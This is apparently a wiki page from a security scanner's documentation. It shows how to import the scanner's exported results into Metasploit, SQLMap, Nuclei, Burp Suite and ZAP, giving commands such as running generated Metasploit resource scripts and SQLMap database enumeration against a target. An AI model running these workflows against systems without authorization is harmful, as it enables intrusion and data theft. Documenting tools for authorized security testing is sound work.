# waduh_target_exploitation_guide_20240115_143022.txt
```

### Tool-Specific Workflows

**Metasploit:**
```bash
# Start Metasploit
msfconsole -r ./complete_export/waduh_target_metasploit_*.rc

# Within msf
msf6 > sessions -l
msf6 > loot
```

**SQLMap:**
```bash
# Run all SQLMap commands
bash ./complete_export/waduh_target_sqlmap_*.txt

# Or specific command
sqlmap -u "..." --batch --dbs
```

**Nuclei:**
```bash
# Scan with Nuclei
nuclei -t ./complete_export/waduh_target_nuclei_*.yaml \
  -u https://target.com \
  -json -o nuclei_results.json
```

**Burp Suite:**
```
1. Open Burp Suite Pro
2. Target → Right-click → Import scan results
3. Select waduh_target_burp_*.xml
```

**ZAP:**
```bash
# CLI
zap.sh -session ./complete_export/waduh_target_zap_*.xml

# Or GUI
File → Open Session → Select waduh_target_zap_*.xml
```

---

[⬅️ Back to Home](Home) | [➡️ Next: Understanding Reports](Understanding-Reports)
